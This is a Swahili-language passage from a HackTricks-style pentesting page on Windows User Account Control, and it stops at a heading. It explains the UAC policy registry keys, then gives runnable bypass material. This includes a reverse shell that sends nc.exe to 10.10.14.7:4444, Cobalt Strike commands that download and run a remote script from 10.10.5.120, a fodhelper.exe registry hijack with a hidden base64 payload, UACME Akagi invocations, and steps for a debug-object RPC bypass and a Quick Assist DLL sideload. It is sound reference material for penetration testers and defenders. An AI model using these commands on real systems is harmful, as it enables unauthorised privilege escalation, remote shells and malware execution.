# <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Udhibiti wa Akaunti za Mtumiaji

{{#include ../../banners/hacktricks-training.md}}

## UAC

[Udhibiti wa Akaunti za Mtumiaji (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) ni kipengele kinachowezesha **kidokezo cha kuomba idhini kwa shughuli zinazohitaji ruhusa za juu**. Programu zina viwango tofauti vya `integrity`, na programu yenye **kiwango cha juu** inaweza kutekeleza kazi ambazo **zinaweza kuhatarisha mfumo**. UAC inapowezeshwa, programu na kazi **huendeshwa chini ya muktadha wa usalama wa akaunti isiyo ya msimamizi** kila wakati, isipokuwa msimamizi aidhinishe wazi programu/kazi hizi kupata ufikiaji wa kiwango cha msimamizi kwenye mfumo ili ziendeshwe. Ni kipengele cha urahisi kinachowalinda wasimamizi dhidi ya mabadiliko yasiyokusudiwa, lakini hakichukuliwi kuwa mpaka wa usalama.<sup>[[2]](#references)</sup>

Kwa maelezo zaidi kuhusu viwango vya uadilifu:


{{#ref}}
../windows-local-privilege-escalation/integrity-levels.md
{{#endref}}

UAC inapowashwa, mtumiaji msimamizi hupewa tokeni 2: tokeni ya mtumiaji wa kawaida, ya kutekeleza shughuli za kawaida katika kiwango cha uadilifu wa kati, na tokeni yenye haki za msimamizi.

[Ukurasa huu](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) unaeleza kwa kina jinsi UAC inavyofanya kazi na unajumuisha mchakato wa kuingia, matumizi ya mtumiaji, na usanifu wa UAC.<sup>[[2]](#references)</sup> Wasimamizi wanaweza kutumia sera za usalama kusanidi jinsi UAC inavyofanya kazi kulingana na mahitaji ya shirika lao kwenye kompyuta husika (kwa kutumia secpol.msc), au kusanidi mipangilio na kuisambaza kupitia Vipengee vya Sera ya Kikundi (GPO) katika mazingira ya kikoa cha Active Directory. Mipangilio mbalimbali imefafanuliwa kwa kina [hapa](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings). Kuna mipangilio 10 ya Sera ya Kikundi inayoweza kuwekwa kwa UAC. Jedwali lifuatalo lina maelezo zaidi:

| Mpangilio wa Sera ya Kikundi                                                                                                                                                                                                                                                                                                                                                           | Ufunguo wa Usajili                | Mpangilio Chaguomsingi                                              |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------- | ------------------------------------------------------------ |
| [Udhibiti wa Akaunti za Mtumiaji: Hali ya Idhini ya Msimamizi kwa akaunti ya Msimamizi iliyojengewa ndani](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-admin-approval-mode-for-the-built-in-administrator-account)                                                                                                           | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\FilterAdministratorToken`   | `0` (Imezimwa)                                             |
| [Udhibiti wa Akaunti za Mtumiaji: Tabia ya kidokezo cha kuinua ruhusa kwa wasimamizi katika Hali ya Idhini ya Msimamizi](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-administrators-in-admin-approval-mode)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` | `5` (Omba idhini kwa programu zisizo za Windows kwenye eneo-kazi salama) |
| [Udhibiti wa Akaunti za Mtumiaji: Tabia ya kidokezo cha kuinua ruhusa kwa watumiaji wa kawaida](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-standard-users)                                                                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorUser`  | `1` (Omba vitambulisho vya kuingia kwenye eneo-kazi salama)         |
| [Udhibiti wa Akaunti za Mtumiaji: Tambua usakinishaji wa programu na uombe kuinua ruhusa](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-detect-application-installations-and-prompt-for-elevation)                                                                                                 | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableInstallerDetection`   | `1` (Imewashwa; imezimwa kwa chaguomsingi katika matoleo ya Enterprise)           |
| [Udhibiti wa Akaunti ya Mtumiaji: Pandisha kiwango cha utekelezaji wa programu zinazotekelezeka zilizotiwa saini na kuthibitishwa pekee](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-executables-that-are-signed-and-validated)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ValidateAdminCodeSignatures` | `0` (Imezimwa)                                             |
| [Udhibiti wa Akaunti ya Mtumiaji: Pandisha kiwango cha programu za UIAccess zilizosakinishwa katika maeneo salama pekee](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-uiaccess-applications-that-are-installed-in-secure-locations)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableSecureUIAPaths`       | `1` (Imewashwa)                                              |
| [Udhibiti wa Akaunti ya Mtumiaji: Tekeleza wasimamizi wote katika Hali ya Uidhinishaji wa Msimamizi](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-run-all-administrators-in-admin-approval-mode)                                                                                                                            | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA`                  | `1` (Imewashwa)                                              |
| [Udhibiti wa Akaunti ya Mtumiaji: Ruhusu programu za UIAccess kuomba kupandishwa kiwango bila kutumia eneo-kazi salama](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-allow-uiaccess-applications-to-prompt-for-elevation-without-using-the-secure-desktop)                                   | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableUIADesktopToggle`     | `0` (Imezimwa)                                             |
| [Udhibiti wa Akaunti ya Mtumiaji: Badili hadi eneo-kazi salama unapoomba kupandishwa kiwango](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-switch-to-the-secure-desktop-when-prompting-for-elevation)                                                                               | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\PromptOnSecureDesktop`      | `1` (Imewashwa)                                              |
| [Udhibiti wa Akaunti ya Mtumiaji: Hamishia kushindwa kwa uandishi wa faili na sajili kwenye maeneo ya kila mtumiaji](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-virtualize-file-and-registry-write-failures-to-per-user-locations)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableVirtualization`       | `1` (Imewashwa)                                              |

### <span class="translation-source-anchor" id="policies-for-installing-software-on-windows"></span>Sera za kusakinisha programu kwenye Windows

**Sera za usalama za ndani** ("secpol.msc" kwenye mifumo mingi) husanidiwa kwa chaguomsingi ili **kuzuia watumiaji wasio wasimamizi kusakinisha programu**. Hii inamaanisha kwamba hata kama mtumiaji asiye msimamizi anaweza kupakua kisakinishi cha programu yako, hataweza kukiendesha bila akaunti ya msimamizi.

### <span class="translation-source-anchor" id="registry-keys-to-force-uac-to-ask-for-elevation"></span>Vifunguo vya Sajili vya Kulazimisha UAC Kuomba Kupandishwa Kiwango

Kama mtumiaji wa kawaida asiye na haki za msimamizi, unaweza kuhakikisha kwamba akaunti ya "kawaida" **inaombwa kutoa kitambulisho na UAC** inapojaribu kutekeleza vitendo fulani. Kitendo hiki kitahitaji kurekebisha **vifunguo vya sajili** fulani, ambavyo vinahitaji ruhusa za msimamizi, isipokuwa kama kuna **njia ya kukwepa UAC**, au mshambuliaji tayari ameingia kama msimamizi.

Hata kama mtumiaji yuko katika kundi la **Wasimamizi** , mabadiliko haya humlazimisha mtumiaji **kuingiza tena kitambulisho cha akaunti yake** ili kutekeleza vitendo vya usimamizi.

**Kwa vitendo, hili husaidia tu ikiwa tayari una tokeni iliyopandishwa kiwango, njia ya kukwepa UAC, au usanidi usio sahihi unaokuruhusu kubadilisha funguo hizi; vinginevyo, uandishi kwenye sajili yenyewe huzuiwa.**

Vifunguo na maingizo ya sajili unayopaswa kubadilisha ni haya yafuatayo (pamoja na thamani zake za chaguomsingi kwenye mabano):

- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`:
  - `ConsentPromptBehaviorUser` = 1 (3)
  - `ConsentPromptBehaviorAdmin` = 1 (5)
  - `PromptOnSecureDesktop` = 1 (1)

Hili pia linaweza kufanywa mwenyewe kupitia zana ya Sera ya Usalama ya Ndani. Baada ya kubadilishwa, shughuli za usimamizi humwomba mtumiaji aingize tena kitambulisho chake.

### <span class="translation-source-anchor" id="note"></span>Kumbuka

**Udhibiti wa Akaunti ya Mtumiaji si mpaka wa usalama.** Kwa hiyo, watumiaji wa kawaida hawawezi kutoka kwenye akaunti zao na kupata haki za msimamizi bila kutumia unyonyaji wa kupandisha haki za ndani.

### <span class="translation-source-anchor" id="ask-for-full-computer-access-to-a-user"></span>Mwombe mtumiaji akuruhusu 'ufikiaji kamili wa kompyuta'

```powershell
hostname | Set-Clipboard
Enable-PSRemoting -SkipNetworkProfileCheck -Force

cd C:\Users\hacedorderanas\Desktop
New-PSSession -Name "Case ID: 1527846" -ComputerName hostname
Enter-PSSession -ComputerName hostname
```

### <span class="translation-source-anchor" id="uac-privileges"></span>Haki za UAC

- Hali ya Protected Mode ya Internet Explorer hutumia ukaguzi wa uadilifu kuzuia michakato yenye kiwango cha juu cha uadilifu (kama vile vivinjari vya wavuti) kufikia data yenye kiwango cha chini cha uadilifu (kama vile folda ya faili za muda za Internet). Hili hufanywa kwa kuendesha kivinjari kwa tokeni yenye kiwango cha chini cha uadilifu. Kivinjari kinapojaribu kufikia data iliyohifadhiwa katika eneo lenye kiwango cha chini cha uadilifu, mfumo wa uendeshaji hukagua kiwango cha uadilifu cha mchakato na kuruhusu ufikiaji kulingana na matokeo. Kipengele hiki husaidia kuzuia mashambulizi ya utekelezaji wa msimbo wa mbali kupata ufikiaji wa data nyeti kwenye mfumo.
- Mtumiaji anapoingia kwenye Windows, mfumo huunda tokeni ya ufikiaji iliyo na orodha ya haki za mtumiaji. Haki hufafanuliwa kama mchanganyiko wa ruhusa na uwezo wa mtumiaji. Tokeni pia ina orodha ya vitambulisho vya mtumiaji, ambavyo hutumika kumthibitisha mtumiaji kwenye kompyuta na kwenye rasilimali za mtandao.

### <span class="translation-source-anchor" id="autoadminlogon"></span>Kuingia kiotomatiki kwa msimamizi

Ili kusanidi Windows iingie kiotomatiki kwa mtumiaji maalum wakati wa kuwasha, weka **ufunguo wa sajili wa `AutoAdminLogon`**. Hili ni muhimu kwa mazingira ya vibanda vya huduma au kwa madhumuni ya majaribio. Tumia hii kwenye mifumo salama pekee, kwa kuwa hufichua nenosiri kwenye sajili.

Weka funguo zifuatazo kwa kutumia Kihariri cha Sajili au `reg add`:

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`:
  - `AutoAdminLogon` = 1
  - `DefaultUsername` = jina la mtumiaji
  - `DefaultPassword` = nenosiri

Ili kurejesha tabia ya kawaida ya kuingia, weka `AutoAdminLogon` kuwa 0.

## <span class="translation-source-anchor" id="uac-bypass"></span>Kukwepa UAC

> [!TIP]
> Kumbuka kwamba ikiwa una ufikiaji wa picha wa kompyuta ya mwathiriwa, kukwepa UAC ni rahisi: unaweza kubofya tu "Ndiyo" kidokezo cha UAC kinapoonekana

Kukwepa UAC kunahitajika katika hali ifuatayo: **UAC imewashwa, mchakato wako unaendeshwa katika muktadha wa uadilifu wa wastani, na mtumiaji wako ni mwanachama wa kikundi cha wasimamizi**.

Ni muhimu kutaja kwamba **ni vigumu zaidi kukwepa UAC ikiwa imewekwa kwenye kiwango cha juu zaidi cha usalama (Daima) kuliko ikiwa imewekwa kwenye viwango vingine vyovyote (Chaguomsingi).**

### <span class="translation-source-anchor" id="fast-triage-from-a-medium-integrity-shell"></span>Uchunguzi wa haraka kutoka kwenye ganda lenye uadilifu wa wastani

Kabla ya kujaribu kukwepa, thibitisha kuwa uko katika hali inayofaa na linganisha muundo wa mfumo wa kompyuta na mbinu zinazojulikana kufanya kazi:

```powershell
whoami /groups
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v PromptOnSecureDesktop
powershell -c "Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | select ProductName,DisplayVersion,CurrentBuild,UBR"
schtasks /Query /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
```

Maelezo ya kiutendaji:
- Ikiwa `EnableLUA=0`, huhitaji kukwepa: tokeni yoyote ya msimamizi inaweza kuomba uadilifu wa juu moja kwa moja.
- `ConsentPromptBehaviorAdmin=2` au `5` ndiyo hali ya kawaida kwa mbinu za kujipandisha ruhusa kiotomatiki au za kukwepa zinazotumia COM.
- `Always Notify` huongeza ugumu, lakini bado unapaswa kujaribu muundo husika badala ya kudhani kuwa hautafaulu: UACME bado hufuatilia baadhi ya mbinu `AlwaysNotify compatible` kwenye miundo ya kisasa ya Windows.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="uac-disabled"></span>UAC imezimwa

Ikiwa UAC tayari imezimwa (`ConsentPromptBehaviorAdmin` ni **`0`**), unaweza **kutekeleza reverse shell yenye mapendeleo ya msimamizi** (kiwango cha uadilifu wa juu) kwa kutumia kitu kama:

```bash
#Put your reverse shell instead of "calc.exe"
Start-Process powershell -Verb runAs "calc.exe"
Start-Process powershell -Verb runAs "C:\Windows\Temp\nc.exe -e powershell 10.10.14.7 4444"
```

#### <span class="translation-source-anchor" id="uac-bypass-with-token-duplication"></span>Kukwepa UAC kwa kunakili tokeni

- [https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/](https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/)
- [https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html](https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html)

### <span class="translation-source-anchor" id="local-rpc--reusable-debug-object"></span>RPC ya ndani + kipengee cha utatuzi kinachoweza kutumika tena

Kiolesura cha RPC cha ndani cha AppInfo `201ef99a-7fa0-444c-9399-19ba84f12a1a` kinaweza kuunda mchakato huku utatuzi ukiwa umewashwa. Michakato iliyoundwa kwa utatuzi kwenye uzi uleule hushiriki kipengee cha utatuzi cha uzi huo; tukio la utatuzi la uundaji huwa na kishikio cha mchakato chenye ufikiaji kamili hata kama matokeo ya RPC yenyewe yanatoa ufikiaji wenye mipaka pekee. Hii hubadilisha utumiaji tena wa kipengee cha utatuzi kuwa mbinu ya kukwepa UAC kwa mtumiaji wa kiwango cha uadilifu wa kati aliye mwanachama wa kikundi cha Administrators.<sup>[[11]](#references)[[12]](#references)</sup>

Mlolongo wa hatua unaoweza kutumika ni:<sup>[[11]](#references)[[12]](#references)</sup>

1. Piga mbinu ya RPC ya ndani (moja kwa moja au kupitia `NdrAsyncClientCall`) ili kuunda mchakato wa kujitolea usioinuliwa huku utatuzi ukiwa umewashwa.
2. Uliza `ProcessDebugObjectHandle` kwa `NtQueryInformationProcess`, jitenganishe nayo kwa `NtRemoveProcessDebug`, hifadhi kipengee hicho, kisha usitishe mchakato wa kujitolea.
3. Tumia kiolesura hicho hicho cha RPC kuunda mchakato unaoaminika unaojiinua kiotomatiki, kisha unganisha kipengee kilichohifadhiwa na uzi unaopiga simu kupitia `DbgUiSetThreadDebugObject`.
4. Piga `WaitForDebugEvent` na uchukue kishikio cha mchakato cha `CREATE_PROCESS_DEBUG_EVENT`; nakili kishikio hicho kwa `NtDuplicateObject` kabla ya kuendelea.
5. Toa kishikio kilichonakiliwa kwa `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, ...)` na uzindue mzigo wa programu kwa muundo wa maelezo ya uanzishaji uliopanuliwa. Hii hutumia tena muktadha wa mchakato ulioinuliwa na pia huupa mchakato mtoto uhusiano wa mzazi unaoonekana kuaminika.

Fuatilia mfuatano mfupi wa hatua badala ya kutafuta tu jozi ya programu inayojiinua kiotomatiki: uundaji wa mchakato kupitia RPC ya ndani ya AppInfo, maulizo ya `ProcessDebugObjectHandle`, kujitenga/kuunganisha tena kitatuzi, tukio la uundaji wa utatuzi linalotokea mara moja, kunakili vishikio, na mchakato mtoto ambaye mzazi aliyerekodiwa haulingani na mchakato uliotekeleza API za uundaji.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="very-basic-uac-bypass-full-file-system-access"></span>"Kukwepa" UAC kwa **urahisi** (ufikiaji kamili wa mfumo wa faili)

Ikiwa una shell ya mtumiaji aliye ndani ya kikundi cha Administrators, unaweza **kuambatisha kishiriki cha C$** kupitia SMB (mfumo wa faili) kwenye diski mpya ya ndani, na utapata **ufikiaji wa kila kitu kilicho ndani ya mfumo wa faili** (hata folda ya nyumbani ya Administrator).

> [!WARNING]
> **Inaonekana mbinu hii haifanyi kazi tena**

```bash
net use Z: \\127.0.0.1\c$
cd C$

#Or you could just access it:
dir \\127.0.0.1\c$\Users\Administrator\Desktop
```

### <span class="translation-source-anchor" id="uac-bypass-with-cobalt-strike"></span>Kukwepa UAC kwa kutumia Cobalt Strike

Mbinu za Cobalt Strike zitafanya kazi tu ikiwa UAC haijawekwa katika kiwango chake cha juu zaidi cha usalama

```bash
# UAC bypass via token duplication
elevate uac-token-duplication [listener_name]
# UAC bypass via service
elevate svc-exe [listener_name]

# Bypass UAC with Token Duplication
runasadmin uac-token-duplication powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
# Bypass UAC with CMSTPLUA COM interface
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
```

**Empire** na **Metasploit** pia zina moduli kadhaa za **kukwepa** **UAC**.

### <span class="translation-source-anchor" id="elevated-com-interfaces-icmluautil--cmstplua"></span>Violesura vya COM vilivyoinuliwa (`ICMLuaUtil` / `CMSTPLUA`)

Vipengee vya COM vinavyojiinua kiotomatiki bado ni njia ya vitendo ya kutumia UAC katika matoleo ya kisasa. UACME bado inafuatilia `ICMLuaUtil` kama inayofanya kazi katika matoleo ya sasa ya Windows, na zana za mashambulizi zinaendelea kurekebisha `CMSTPLUA` kwa kuchanganya mchakato wa eneo-kazi unaoingiliana, utekelezaji wa biti 64, na wakati mwingine kujifanya kuwa PEB/mchakato mwingine kabla ya kuita COM Elevation Moniker.<sup>[[3]](#references)</sup>

Vidokezo vya vitendo:
- Pendelea mchakato wa **64-bit** katika **kipindi shirikishi** cha mtumiaji (kwa kawaida `explorer.exe` au mchakato ulioanzishwa nayo).
- Ikiwa shell ghafi itashindwa, jaribu tena kutoka kwenye utekelezaji wa BOF / UACME badala ya wrapper rahisi ya `CreateProcess`.
- Tarajia utekelezaji wa mtoto kufanyika katika **mchakato tofauti ulioinuliwa**; BOF nyingi haziinui beacon ya sasa papo hapo.

### KRBUACBypass

Nyaraka na zana katika [https://github.com/wh0amitz/KRBUACBypass](https://github.com/wh0amitz/KRBUACBypass)

### <span class="translation-source-anchor" id="uac-bypass-exploits"></span>Matumizi mabaya ya kupita UAC

[**UACME**](https://github.com/hfiref0x/UACME) ni mkusanyiko wa mbinu za kupita UAC. Iunde kwa Visual Studio au MSBuild; ujenzi huunda faili kadhaa zinazoweza kutekelezwa (kwa mfano, `Source\Akagi\output\x64\Debug\Akagi.exe`), kwa hivyo chagua mbinu inayofaa kwa toleo la mfumo lengwa.<sup>[[3]](#references)</sup>\
Kuwa mwangalifu: baadhi ya mbinu za kupita UAC huanzisha programu zinazoonekana au madirisha ya maulizo yanayoweza kumtahadharisha mtumiaji.<sup>[[3]](#references)</sup>

UACME ina **toleo la build ambalo kila mbinu ilianza kufanya kazi**.<sup>[[3]](#references)</sup> Unaweza kutafuta mbinu inayohusu matoleo yako:

```powershell
PS C:\> [environment]::OSVersion.Version

Major  Minor  Build  Revision
-----  -----  -----  --------
10     0      14393  0
```

Pia, kwa kutumia ukurasa [huu](https://en.wikipedia.org/wiki/Windows_10_version_history) unaweza kupata toleo la Windows `1607` kutoka kwa matoleo ya build.

Utaratibu wa vitendo ni **kubaini alama ya build ya mashine** kwanza, kisha tu kutumia mbinu inayolingana:

```cmd
python main.py --scan uac
Akagi64.exe 33 C:\Windows\System32\cmd.exe
```

- `WinPwnage` hulinganisha kwa haraka build ya ndani na mbinu zake za UAC zinazojulikana, jambo linalofaa kwa kuondoa PoC zisizofanya kazi mapema.<sup>[[4]](#references)</sup>
- `UACME` bado ndiyo katalogi bora ya umma ya kuoanisha mbinu ya kupita UAC na build mahususi. Toleo la 3.7.1 liliongeza mbinu za 83–85, huku toleo lililotangulia likijaribu tena mbinu zilizokuwepo kwenye **Windows 11 25H2**; angalia tena jedwali la mbinu na maelezo ya toleo badala ya kudhani kuwa PoC ya zamani bado inafanya kazi bila mabadiliko.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="always-notify-capable-wnfuiaccess-chains-uacme-371"></span>Minyororo ya WNF/UIAccess inayoweza kufanya kazi hata ikiwa Always Notify imewashwa (UACME 3.7.1)

`Always Notify` haizuii kila njia ya kupita UAC. UACME 3.7.1 inatekeleza mbinu tatu mpya za x64 zinazochanganya hali ya mazingira/protokali inayodhibitiwa na mtumiaji na tabia ya kazi zilizopangwa au UIAccess yenye ruhusa za juu, na kuzibainisha zote kuwa `AlwaysNotify compatible`:<sup>[[3]](#references)[[9]](#references)</sup>

- **83 — UnifiedConsent:** elekeza upya `SystemRoot` ili `\Microsoft\Windows\ConsentUX\UnifiedConsent\UnifiedConsentSyncTask` inayochochewa na WNF isababishe `taskhostw.exe` yenye ruhusa za juu kupakia kando `unifiedconsent.dll`. UACME huifuatilia kuanzia Windows 10 build 19041.
- **84 — TabTip:** tumia mbinu hiyohiyo ya kigezo cha mazingira dhidi ya UIAccess `TabTip.exe`, ambayo hupakia `windows.storage.dll`, `ApplicationTargetedFeatureDatabase.dll`, au `rsaenh.dll` kulingana na build, kisha hamia kutoka kwenye muktadha wa UIAccess wa uadilifu wa juu unaotokana na hilo. UACME huifuatilia kuanzia Windows 8.1 / Server 2016.
- **85 — Narrator:** teka protokali ya `feedback-hub` ya kila mtumiaji, endesha Narrator kwa `Alt+CapsLock+F`, kisha anzisha nakala inayoweza kuandikwa ya `osk.exe` inayopakia kando `OskSupport.dll`. Hii inahitaji eneo-kazi shirikishi, na hufuatiliwa kuanzia Windows 10 1809 / Server 2019.

Baada ya kuunda vitengo vya payload na Akagi kama ilivyoelezwa kwenye nyaraka za UACME, tumia nambari ya mbinu inayolingana (amri ya hiari hutumia `cmd.exe` kwa chaguomsingi):

```cmd
Akagi64.exe 83 C:\Windows\System32\cmd.exe
Akagi64.exe 84 C:\Windows\System32\cmd.exe
Akagi64.exe 85 C:\Windows\System32\cmd.exe
```

Mbinu za 84 na 85 zinategemea UIAccess/mawasiliano na eneo-kazi, kwa hivyo usitarajie zifanye kazi bila mabadiliko kutoka Session 0 au shell ya huduma isiyo shirikishi. Zote tatu hubadilisha hali ya mazingira/protokali na kuweka DLL; kagua utekelezaji na uondoe mabaki hayo baada ya majaribio.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="quick-assist-webview2-loader-override-always-notify"></span>Ubatilishaji wa kipakiaji cha WebView2 cha Quick Assist (Arifu Kila Wakati)

Kwenye UAC ya kawaida, `QuickAssist.exe` iliyotiwa sahihi ya UIAccess inaweza kuanza bila kidokezo cha idhini hata ikiwa **Arifu Kila Wakati**. Kipakiaji chake cha WebView2 kinakubali ubatilishaji wa kila mtumiaji `HKCU\Software\Policies\Microsoft\Edge\WebView2\BrowserExecutableFolder`, wenye thamani ya mfuatano ya `QuickAssist.exe` inayoelekeza kwenye folda iliyochaguliwa. Ikiwa folda hiyo ina DLL hasidi katika `EBWebView\x64\EmbeddedBrowserWebView.dll` (au `x86` kwa toleo la biti 32), DLL hupakiwa ndani ya mchakato wa UIAccess wenye uadilifu wa Juu. Hii **bado si tokeni ya msimamizi**: ili kupata haki za msimamizi, hamia kwenye mchakato uliopo wenye uadilifu wa Juu na dirisha kwenye eneo-kazi hilohilo, au anzisha kazi iliyoinuliwa inayoweza kufikiwa ambayo itaunda moja, kwa kutumia [utaratibu wa ndoano ya dirisha/kipini cha mchakato wa UIAccess](../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md#why-uiaccess-enables-an-admin-protection-escape).<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup>

PoC ya awali huweka pamoja DLL ya WebView2 na rasilimali ya toleo, huandika ubatilishaji wa muda, huzindua `ms-quick-assist:`, kisha huondoa vizalia vyake. Unda PoC na DLL yake ya mfano, kisha ujaribu ukiwa katika kipindi shirikishi cha mteja kilicho na Quick Assist na WebView2; mbinu ya **81** katika UACME ni utekelezaji mwingine. Usidhani kwamba hili litafanya kazi kwenye miundo ya sasa ya **Ulinzi wa Msimamizi** : Microsoft ilibadilisha uzinduzi wa UIAccess utumie tokeni ya kivuli ya msimamizi iliyochujwa, na kuondoa sharti la awali la wasifu wa mtumiaji kushirikiwa kwa ubatilishaji huu wa kipakiaji.<sup>[[17]](#references)[[3]](#references)[[19]](#references)</sup>

```cmd
QuickAssist_UAC_Bypass.exe OskSupport.dll
```

### <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack"></span>UAC Bypass – fodhelper.exe (Utekaji wa sajili)

Binari inayoaminika `fodhelper.exe` hujiinua kiotomatiki katika matoleo ya kisasa ya Windows. Inapozinduliwa, huuliza njia ya sajili ya kila mtumiaji iliyo hapa chini bila kuthibitisha kitenzi cha `DelegateExecute`. Kuweka amri hapo humwezesha mchakato wenye Uadilifu wa Kati (mtumiaji ni mwanachama wa Administrators) kuanzisha mchakato wenye Uadilifu wa Juu bila kidokezo cha UAC.

Njia ya sajili inayoulizwa na fodhelper:
```text
HKCU\Software\Classes\ms-settings\Shell\Open\command
```

<details>
<summary>Hatua za PowerShell (weka programu yako ya kutekeleza, kisha anzisha)</summary>

```powershell
# Optional: from a 32-bit shell on 64-bit Windows, spawn a 64-bit PowerShell for stability
C:\\Windows\\sysnative\\WindowsPowerShell\\v1.0\\powershell -nop -w hidden -c "$PSVersionTable.PSEdition"

# 1) Create the vulnerable key and values
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force | Out-Null

# 2) Set default command to your payload (example: reverse shell or cmd)
# Replace <BASE64_PS> with your base64-encoded PowerShell (or any command)
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -e <BASE64_PS>" -Force

# 3) Trigger auto-elevation
Start-Process -FilePath "C:\\Windows\\System32\\fodhelper.exe"

# 4) (Recommended) Cleanup
Remove-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open" -Recurse -Force
```

</details>
Notes:
- Hufanya kazi ikiwa mtumiaji wa sasa ni mwanachama wa Administrators na kiwango cha UAC ni chaguomsingi/rahisi (si Always Notify yenye vizuizi vya ziada).
- Tumia njia ya `sysnative` kuanzisha PowerShell ya biti 64 kutoka kwa mchakato wa biti 32 kwenye Windows ya biti 64.
- Payload inaweza kuwa amri yoyote (PowerShell, cmd, au njia ya EXE). Epuka violesura vya kuuliza mtumiaji kwa ajili ya kujificha.

#### <span class="translation-source-anchor" id="computerdefaultsexe-trigger-for-the-same-ms-settings-handler"></span>Kuanzisha kupitia `ComputerDefaults.exe` kwa kidhibiti kilekile cha `ms-settings`

`ComputerDefaults.exe` hutumia uhusiano uleule wa `ms-settings\Shell\Open\command` wa kila mtumiaji kama `fodhelper.exe`.<sup>[[13]](#references)[[14]](#references)</sup> Baada ya kuweka amri chaguomsingi na thamani tupu ya `DelegateExecute` iliyo hapo juu, tumia `Start-Process "$env:WINDIR\System32\ComputerDefaults.exe"` kama njia mbadala ya kuanzisha; usirudie usanidi wa sajili.<sup>[[13]](#references)[[14]](#references)</sup> Masharti ya msimamizi mwenye uadilifu wa kati na sera ya UAC yaliyo kwenye maelezo ya `fodhelper.exe` hapo juu bado yanatumika.<sup>[[2]](#references)[[3]](#references)</sup> UACME inaorodhesha njia hii ya kuanzisha kuanzia Windows 10 RS4 (build 17134), kwa hiyo ithibitishe kwenye build lengwa.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="curverextension-hijack-variant-hkcu-only"></span>Aina ya utekaji ya CurVer/kiendelezi (HKCU pekee)

